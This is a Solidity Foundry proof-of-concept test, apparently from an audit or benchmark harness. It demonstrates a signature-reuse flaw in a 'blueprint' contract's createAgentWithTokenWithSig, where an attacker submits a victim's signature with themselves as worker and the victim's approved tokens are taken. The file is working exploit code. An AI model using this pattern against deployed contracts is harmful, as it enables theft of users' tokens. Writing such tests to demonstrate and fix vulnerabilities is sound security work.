// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_467_L04_r1 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    address private victim;
    address private attacker;
    bytes32 private projectId;
    string private constant BASE64_PROPOSAL = "proposal";
    string private constant SERVER_URL = "https://server.example";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 victimPk = 0xB0B;
        victim = vm.addr(victimPk);
        attacker = address(0xBAD);
        projectId = keccak256("exploit-project");

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();
        mockToken.mint(victim, COST);

        vm.prank(victim);
        mockToken.approve(address(blueprint), COST);

        _registerAttackerWorker();

        bytes memory sig = _sign(victimPk);
        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            projectId,
            BASE64_PROPOSAL,
            attacker,
            SERVER_URL,
            address(mockToken),
            sig
        );

        assertEq(mockToken.balanceOf(victim), beforeBal - COST, "victim did not lose tokens");

        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, attacker, "request not assigned to attacker worker");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _registerAttackerWorker() private {
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"deadbeef");
        assertGt(blueprint.getWorkerPublicKey(attacker).length, 0, "worker not registered");
    }

    function _sign(uint256 pk) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, BASE64_PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
